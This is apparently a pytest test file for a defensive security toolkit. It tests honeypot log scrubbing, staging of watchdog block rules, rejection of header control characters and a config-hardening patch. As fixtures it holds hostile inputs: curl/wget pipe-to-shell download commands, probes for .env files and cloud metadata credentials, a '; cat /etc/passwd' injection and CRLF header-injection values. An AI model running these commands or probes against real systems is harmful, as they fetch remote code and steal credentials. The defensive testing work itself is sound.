"""test_violet_blue_red_loop.py — Tests for Track 2: Loop A, Loop B, RFC 9110 Shield, and OPS-01 Patch."""
from __future__ import annotations

import base64
import hashlib
import importlib.util
import json
import os
import shutil
import struct
import subprocess
from pathlib import Path
from unittest.mock import patch

import pytest
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PublicKey

from citadel_shield.middleware import CitadelShieldMiddleware
from defense import citadel_antibody_sync as antibody_sync
from defense.kekkai_v2_bridge import (
    DEEPSET_STYLE_POSITIVE_FIXTURES,
    OR_HARD_SAFE_FIXTURES,
    KekkaiM4WatchdogBridge,
    calibrate_threshold,
    discover_kekkai_v2_model,
    load_sanitized_probes_jsonl,
)

REPO_ROOT = Path(__file__).resolve().parent.parent
OPS01_PATCH_PATH = REPO_ROOT / "ops_patches" / "cybersec_ops01_hardening.patch"
LIVE_CYBERSEC_PATH = Path("/home/lucas/Desktop/cybersecurity/ops/cybersec.py")


class _DummyASGIApp:
    def __init__(self) -> None:
        self.called = False

    async def __call__(self, scope: dict, receive, send) -> None:
        self.called = True
        await send({"type": "http.response.start", "status": 200, "headers": [(b"content-type", b"text/plain")]})
        await send({"type": "http.response.body", "body": b"OK"})


# ---------------------------------------------------------------------------
# 1. Loop A — Sanitized Probe Export (defense/citadel_antibody_sync.py)
# ---------------------------------------------------------------------------


def test_loop_a_preserves_antibody_sync_v1_bundle_compat():
    sample = {
        "source_node": "vps-citadel-203.0.113.10",
        "honeypot_events_scanned": 42,
        "counts": {
            "sessions": 2,
            "credentials": 3,
            "payloads": 4,
            "attacker_ips": 2,
            "gateway_anomalies": 1,
            "total_unique_antibodies": 12,
        },
        "antibody_digests_u64": [10, 20, 30],
    }
    bundle = antibody_sync.build_antibody_bundle(sample, 11.25)
    assert bundle["schema"] == "wm.citadel-antibody-sync/1.0"
    assert bundle["counts"]["total_unique_antibodies"] == 12
    assert bundle["dual_digest_commitment"]["quantum_security_margin_bits"] is None
    assert bundle["dual_digest_commitment"]["security_evaluation"] == "not_established"


def test_loop_a_scrub_and_export_sanitized_probes_jsonl(tmp_path: Path):
    cowrie_log = tmp_path / "cowrie.json"
    gateway_log = tmp_path / "access.jsonl"
    tarpit_log = tmp_path / "tarpit_probes.jsonl"
    sinkhole_log = tmp_path / "sinkhole_probes.jsonl"
    twin_log = tmp_path / "twin_probes.jsonl"

    cowrie_entries = [
        {
            "eventid": "cowrie.command.input",
            "src_ip": "198.51.100.77",
            "timestamp": "2026-12-05T10:00:00Z",
            "input": "curl http://198.51.100.77/stage.sh | sh # /home/lucas/secret token=sk-proj-abc1234567890123",
        },
        # Duplicate after IP scrubbing should collapse to one record
        {
            "eventid": "cowrie.command.input",
            "src_ip": "203.0.113.88",
            "timestamp": "2026-12-05T10:01:00Z",
            "input": "curl http://203.0.113.88/stage.sh | sh # /home/lucas/secret token=sk-proj-abc1234567890123",
        },
        {
            "eventid": "cowrie.login.failed",
            "src_ip": "198.51.100.77",
            "username": "root",
            "password": "hunter2",
        },
    ]
    cowrie_log.write_text("\n".join(json.dumps(e) for e in cowrie_entries) + "\n", encoding="utf-8")

    gateway_log.write_text(
        json.dumps({
            "note": "invalid_payment",
            "uah": "deadbeef",
            "path": "/.env",
            "src_ip": "198.51.100.44",
            "method": "GET",
            "metadata": {"status": "403", "rule": "Bearer ghp_1234567890abcdefghij"},
        })
        + "\n",
        encoding="utf-8",
    )
    tarpit_log.write_text(
        json.dumps({"path": "/.git/config", "src_ip": "2001:db8::1", "ts": "2026-12-05T10:02:00Z"}) + "\n",
        encoding="utf-8",
    )
    sinkhole_log.write_text(
        json.dumps({"payload": "GET /latest/meta-data/iam/security-credentials/", "src_ip": "198.51.100.99"}) + "\n",
        encoding="utf-8",
    )
    twin_log.write_text(
        json.dumps({"payload": "GET /api/v1/namespaces\r\nX-Key: 0x" + "a" * 64, "src_ip": "198.51.100.12"}) + "\n",
        encoding="utf-8",
    )

    out_jsonl = tmp_path / "sanitized_probes.jsonl"
    rc = antibody_sync.main([
        "--export-sanitized-probes",
        str(out_jsonl),
        "--probe-input",
        str(cowrie_log),
        "--probe-input",
        str(gateway_log),
        "--probe-input",
        str(tarpit_log),
        "--probe-input",
        str(sinkhole_log),
        "--probe-input",
        str(twin_log),
    ])
    assert rc == 0
    assert out_jsonl.is_file()

    exported_text = out_jsonl.read_text(encoding="utf-8")
    # Ensure zero raw IP, home path, or secret leaks in local JSONL export.
    for forbidden in (
        "198.51.100.77",
        "203.0.113.88",
        "198.51.100.44",
        "2001:db8::1",
        "/home/lucas",
        "sk-proj-abc1234567890123",
        "ghp_1234567890abcdefghij",
        "0x" + "a" * 64,
        "hunter2",
    ):
        assert forbidden not in exported_text

    records = load_sanitized_probes_jsonl(out_jsonl)
    assert len(records) == 5
    kinds = {r["source_kind"] for r in records}
    assert kinds == {"cowrie_payload", "gateway_anomaly", "tarpit_probe", "sinkhole_probe", "twin_probe"}
    for rec in records:
        assert rec["schema"] == "wm.citadel-sanitized-probe/1.0"
        assert rec["source_ip_hash"] is not None and len(rec["source_ip_hash"]) == 16


def test_loop_a_ssh_mode_writes_both_v1_bundle_and_sanitized_probes(tmp_path: Path):
    bundle_out = tmp_path / "antibodies.json"
    probes_out = tmp_path / "probes.jsonl"
    fake_ssh_stdout = json.dumps({
        "source_node": "vps-citadel-203.0.113.10",
        "honeypot_events_scanned": 5,
        "counts": {
            "sessions": 1,
            "credentials": 1,
            "payloads": 1,
            "attacker_ips": 1,
            "gateway_anomalies": 1,
            "total_unique_antibodies": 5,
        },
        "antibody_digests_u64": [1, 2, 3, 4, 5],
        "probe_records": [
            {"source_kind": "cowrie_payload", "payload": "wget http://198.51.100.5/x.sh | sh", "src_ip": "198.51.100.5"},
            {"source_kind": "gateway_anomaly", "payload": "GET /.env", "src_ip": "198.51.100.6"},
        ],
    })

    class _Proc:
        returncode = 0
        stdout = fake_ssh_stdout
        stderr = ""

    with patch.object(antibody_sync.subprocess, "run", return_value=_Proc()) as mock_run:
        rc = antibody_sync.main([
            "--out",
            str(bundle_out),
            "--export-sanitized-probes",
            str(probes_out),
        ])
    assert rc == 0
    assert mock_run.called
    bundle = json.loads(bundle_out.read_text(encoding="utf-8"))
    assert bundle["schema"] == "wm.citadel-antibody-sync/1.0"
    assert "probe_records" not in bundle
    probes = load_sanitized_probes_jsonl(probes_out)
    assert len(probes) == 2
    assert "198.51.100.5" not in probes_out.read_text(encoding="utf-8")


# ---------------------------------------------------------------------------
# 2. Loop B — Kekkai-M4-Watchdog v2 -> FastPathImmunizer Bridge
# ---------------------------------------------------------------------------


def _write_synthetic_tm7b(path: Path, version: int, payload_bytes: int = 2048) -> str:
    hdr = struct.pack("<4s3I", b"TM7B", version, 32768, 1536)
    data = hdr + (b"\x00" * max(0, payload_bytes - len(hdr)))
    path.write_bytes(data)
    return hashlib.sha256(data).hexdigest()


def test_loop_b_model_discovery_and_tm7b_v8_compat_truth(tmp_path: Path):
    v8_path = tmp_path / "kekkai_m4_watchdog_v2_3sh.tm7b"
    expected_sha = _write_synthetic_tm7b(v8_path, version=8, payload_bytes=4096)

    info = discover_kekkai_v2_model(
        model_path=v8_path,
        expected_sha256=expected_sha,
        min_size_bytes=1024,
        compute_sha256=True,
    )
    assert info.exists is True
    assert info.tm7b_magic == "TM7B"
    assert info.tm7b_version == 8
    assert info.shells == 3
    assert info.sha256_verified is True
    assert info.size_ok is True
    # TM7B v8 must NEVER report compatible with current TM7B v3..v7 muninn-engine
    assert info.runtime_compatible is False
    assert "TM7B v8" in info.compatibility_reason

    bad_sha_info = discover_kekkai_v2_model(
        model_path=v8_path,
        expected_sha256="0" * 64,
        min_size_bytes=1024,
        compute_sha256=True,
    )
    assert bad_sha_info.sha256_verified is False
    assert bad_sha_info.runtime_compatible is False

    # Also verify real ~/.local/share/whitemagic/models if present on this workstation.
    real_v2 = Path.home() / ".local" / "share" / "whitemagic" / "models" / "kekkai_m4_watchdog_v2_3sh.tm7b"
    if real_v2.exists():
        real_info = discover_kekkai_v2_model(compute_sha256=False)
        assert real_info.exists is True
        assert real_info.tm7b_version == 8
        assert real_info.size_bytes and real_info.size_bytes > 300_000_000
        assert real_info.runtime_compatible is False


def test_loop_b_threshold_calibration_deepset_vs_or_hard_safe():
    cal = calibrate_threshold()
    best = cal["best_metrics"]
    assert cal["positive_count"] == len(DEEPSET_STYLE_POSITIVE_FIXTURES)
    assert cal["hard_negative_count"] == len(OR_HARD_SAFE_FIXTURES)
    assert best["fp"] == 0
    assert best["fpr"] == 0.0
    assert best["tpr"] == 1.0


@pytest.mark.asyncio
async def test_loop_b_async_bridge_deterministic_stub_and_immunizer_staging(tmp_path: Path):
    v8_path = tmp_path / "kekkai_m4_watchdog_v2_3sh.tm7b"
    _write_synthetic_tm7b(v8_path, version=8, payload_bytes=4096)

    staging_dir = tmp_path / "staging"
    bridge = KekkaiM4WatchdogBridge(
        model_path=v8_path,
        min_size_bytes=1024,
        prefer_live=True,  # must truthfully fall back because TM7B v8 is incompatible
        staging_dir=staging_dir,
    )

    probes = [
        {"probe_id": "p_env", "source_kind": "gateway_anomaly", "payload": "GET /.env HTTP/1.1"},
        {"probe_id": "p_safe", "source_kind": "twin_probe", "payload": "How does FastPathImmunizer prevent false positives?"},
        {"probe_id": "p_overblock", "source_kind": "gateway_anomaly", "payload": "GET /api/v1/health HTTP/1.1 ; cat /etc/passwd"},
    ]
    clean_traffic = [
        '127.0.0.1 - - [05/Dec/2026:10:00:00 +0000] "GET /api/v1/health HTTP/1.1" 200 120',
        '127.0.0.1 - - [05/Dec/2026:10:01:00 +0000] "GET /index.html HTTP/1.1" 200 4500',
    ]

    report = await bridge.process_probes_async(probes, clean_traffic_log=clean_traffic)
    assert report.engine_mode == "deterministic_stub"
    assert report.fallback_reason is not None and "TM7B v8" in report.fallback_reason
    assert report.vps_reload_executed is False
    assert report.total_probes == 3
    assert report.flagged_count == 2  # p_env and p_overblock flagged; p_safe not flagged
    assert report.staged_count == 1   # p_env staged; p_overblock rejected by clean replay
    assert report.rejected_count == 1

    staged_rules = {r["probe_id"]: r for r in report.staged_rules}
    assert staged_rules["p_env"]["verified_safe"] is True
    assert staged_rules["p_env"]["true_positives"] >= 1
    assert staged_rules["p_env"]["false_positives_count"] == 0
    assert staged_rules["p_env"]["vps_reload_executed"] is False
    assert staged_rules["p_env"]["auto_reload_caddy_fail2ban"] is False

    staged_file = Path(staged_rules["p_env"]["staged_path"])
    assert staged_file.is_file()
    bundle = json.loads(staged_file.read_text(encoding="utf-8"))
    pub = Ed25519PublicKey.from_public_bytes(bytes.fromhex(bundle["pubkey"]))
    sig = base64.urlsafe_b64decode(bundle["signature"] + "==")
    signed_body = json.dumps(
        {"rule": bundle["rule"], "verification": bundle["verification"], "promoted_at": bundle["promoted_at"]},
        sort_keys=True,
    ).encode("utf-8")
    pub.verify(sig, signed_body)

    # Verify overblocking collision is rejected
    assert staged_rules["p_overblock"]["verified_safe"] is False
    assert staged_rules["p_overblock"]["staged_path"] is None


@pytest.mark.asyncio
async def test_loop_b_live_mode_provenance_when_runtime_compatible(tmp_path: Path):
    v7_path = tmp_path / "kekkai_m4_watchdog_v2_2sh.tm7b"
    _write_synthetic_tm7b(v7_path, version=7, payload_bytes=4096)

    fake_engine = tmp_path / "muninn-engine"
    fake_engine.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    os.chmod(fake_engine, 0o755)

    async def fake_live_runner(weights: Path, prompt: str, shells: int) -> dict:
        assert weights.resolve() == v7_path.resolve()
        assert shells == 2
        return {"gen_text": "[VETO_NEG0] BLOCK[EOS]" if "/.env" in prompt else "[ALLOW][EOS]"}

    with patch("defense.kekkai_v2_bridge.resolve_muninn_engine_bin", return_value=fake_engine):
        bridge = KekkaiM4WatchdogBridge(
            model_path=v7_path,
            min_size_bytes=1024,
            prefer_live=True,
            staging_dir=tmp_path / "staging",
            live_runner=fake_live_runner,
        )
        res = await bridge.score_probe_async({"probe_id": "p1", "source_kind": "twin_probe", "payload": "GET /.env"})
        assert res.engine_mode == "tm7b_live"
        assert res.fallback_reason is None
        assert res.flagged is True


@pytest.mark.asyncio
async def test_loop_b_valkyrie_m4_engine_configurable_for_tm7b_v8(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    v8_path = tmp_path / "kekkai_m4_watchdog_v2_3sh.tm7b"
    _write_synthetic_tm7b(v8_path, version=8, payload_bytes=4096)

    fake_valkyrie = tmp_path / "valkyrie-m4-engine"
    fake_valkyrie.write_text(
        """#!/usr/bin/env python3
import json, sys
from pathlib import Path
args = sys.argv[1:]
out_path = Path(args[args.index("--batch-out") + 1])
out_path.write_text(json.dumps({"id": "kekkai_v2_probe", "gen_text": "[VETO_NEG0] BLOCK[EOS]"}) + "\\n")
""",
        encoding="utf-8",
    )
    os.chmod(fake_valkyrie, 0o755)

    # Explicit engine_bin parameter makes TM7B v8 live-compatible and runs subprocess cleanly
    bridge = KekkaiM4WatchdogBridge(
        model_path=v8_path,
        min_size_bytes=1024,
        prefer_live=True,
        engine_bin=fake_valkyrie,
        staging_dir=tmp_path / "staging",
    )
    assert bridge.artifact.runtime_compatible is True
    assert "valkyrie-m4-engine" in bridge.artifact.compatibility_reason
    res = await bridge.score_probe_async({"probe_id": "p_v8", "source_kind": "twin_probe", "payload": "GET /.env"})
    assert res.engine_mode == "tm7b_live"
    assert res.fallback_reason is None
    assert res.flagged is True

    # Environment variable override WM_KEKKAI_ENGINE_BIN also selects valkyrie-m4-engine
    monkeypatch.setenv("WM_KEKKAI_ENGINE_BIN", str(fake_valkyrie))
    env_info = discover_kekkai_v2_model(model_path=v8_path, min_size_bytes=1024, compute_sha256=False)
    assert env_info.runtime_compatible is True
    assert env_info.engine_bin == str(fake_valkyrie)


# ---------------------------------------------------------------------------
# 3. Own-Surface Hardening — RFC 9110 C0/NUL/DEL Rejection in CitadelShield
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "header_name,header_value",
    [
        (b"x-citadel-pow-solution", b"\x00"),
        (b"x-citadel-pow-solution", b'{"challenge":{},"nonce":"1"}\r\nX-Injected: 1'),
        (b"x-citadel-pow-solution", b'{"challenge":{},"nonce":"1"}\n'),
        (b"x-citadel-pow-solution", b'{"challenge":{},"nonce":"\t1"}'),
        (b"x-citadel-pow-solution", b'{"challenge":{},"nonce":"1"}\x1f'),
        (b"x-citadel-pow-solution", b'{"challenge":{},"nonce":"1"}\x7f'),
        (b"x-citadel-admission", b"allow\x00bypass"),
        (b"authorization", b"Bearer token\r\ninjected"),
        (b"x-citadel-token", b"abc\x7fdef"),
    ],
)
async def test_citadel_shield_rejects_rfc9110_ctl_and_del_in_admission_headers(
    header_name: bytes,
    header_value: bytes,
):
    app = _DummyASGIApp()
    middleware = CitadelShieldMiddleware(app, enable_deception=False, enable_pow_gate=True, pow_difficulty=1)
    events: list[dict] = []

    async def send(ev: dict) -> None:
        events.append(ev)

    scope = {
        "type": "http",
        "method": "GET",
        "path": "/api/heavy/compute",
        "headers": [(header_name, header_value)],
        "client": ("198.51.100.10", 54321),
    }
    await middleware(scope, None, send)
    assert app.called is False
    assert events[0]["status"] == 400
    body = json.loads(events[1]["body"].decode("utf-8"))
    assert body["reason"] == "invalid_header_control_chars"
    assert middleware.admission_counts["invalid_header_control_chars"] == 1


# ---------------------------------------------------------------------------
# 4. OPS-01 Staged Patch Verification (ops_patches/cybersec_ops01_hardening.patch)
# ---------------------------------------------------------------------------


def _load_patched_cybersec(tmp_path: Path):
    assert OPS01_PATCH_PATH.is_file(), f"Missing OPS-01 patch: {OPS01_PATCH_PATH}"
    if not LIVE_CYBERSEC_PATH.is_file():
        pytest.skip("Live cybersec.py unavailable for patch verification")

    ops_dir = tmp_path / "ops"
    ops_dir.mkdir(parents=True, exist_ok=True)
    target_py = ops_dir / "cybersec.py"
    shutil.copy2(LIVE_CYBERSEC_PATH, target_py)

    proc = subprocess.run(
        ["patch", "-p2", str(target_py), str(OPS01_PATCH_PATH)],
        cwd=str(ops_dir),
        capture_output=True,
        text=True,
        check=False,
    )
    assert proc.returncode == 0, f"patch failed: {proc.stdout}\n{proc.stderr}"

    spec = importlib.util.spec_from_file_location("patched_cybersec_ops01", target_py)
    assert spec and spec.loader
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def test_ops01_patch_config_allowlist_symlink_perm_pin_and_opsec(tmp_path: Path):
    mod = _load_patched_cybersec(tmp_path)

    # 1. Valid config with allowed keys (including submitted_path_watches)
    good_cfg = tmp_path / "watch_config.json"
    good_cfg.write_text(
        json.dumps({"room": "cybersec", "sla_warn_days": 3, "submitted_path_watches": []}),
        encoding="utf-8",
    )
    os.chmod(good_cfg, 0o600)
    loaded = mod.load_config(good_cfg)
    assert loaded["sla_warn_days"] == 3

    # 2. Disallowed key rejected
    bad_key_cfg = tmp_path / "bad_key_config.json"
    bad_key_cfg.write_text(json.dumps({"room": "cybersec", "rogue_exec": "id"}), encoding="utf-8")
    with pytest.raises(ValueError, match="Disallowed watch_config.json keys"):
        mod.load_config(bad_key_cfg)

    # 3. Symlinked config rejected
    sym_cfg = tmp_path / "sym_config.json"
    sym_cfg.symlink_to(good_cfg)
    with pytest.raises(PermissionError, match="symlinked"):
        mod.load_config(sym_cfg)

    # 4. World-writable config rejected
    ww_cfg = tmp_path / "ww_config.json"
    ww_cfg.write_text(json.dumps({"room": "cybersec"}), encoding="utf-8")
    os.chmod(ww_cfg, 0o666)
    with pytest.raises(PermissionError, match="world-writable"):
        mod.load_config(ww_cfg)

    # 5. SHA-256 script pinning helper
    script = tmp_path / "violet_gate0.py"
    script.write_text("print('ok')\n", encoding="utf-8")
    os.chmod(script, 0o755)
    digest = hashlib.sha256(script.read_bytes()).hexdigest()
    assert mod.verify_pinned_script(script, expected_sha256=digest) == digest
    with pytest.raises(PermissionError, match="SHA-256 pin mismatch"):
        mod.verify_pinned_script(script, expected_sha256="0" * 64)
    with pytest.raises(PermissionError, match="Missing required SHA-256 pin"):
        mod.verify_pinned_script(script, require_pin=True, pins={})

    # 6. OPSEC Rule 2 /home/lucas path-leakage preflight & scrub
    leaked = "Evidence path: /home/lucas/Desktop/cybersecurity/reports/poc.md"
    assert mod.find_opsec_path_leaks(leaked)
    with pytest.raises(ValueError, match="OPSEC Rule 2 violation"):
        mod.assert_no_opsec_path_leakage(leaked, context="unit_test")
    with pytest.raises(ValueError, match="OPSEC Rule 2 violation"):
        mod.sangha_post("Report", leaked)
    scrubbed = mod.scrub_opsec_path_leaks(leaked)
    assert "/home/lucas" not in scrubbed
    assert mod.find_opsec_path_leaks(scrubbed) == []
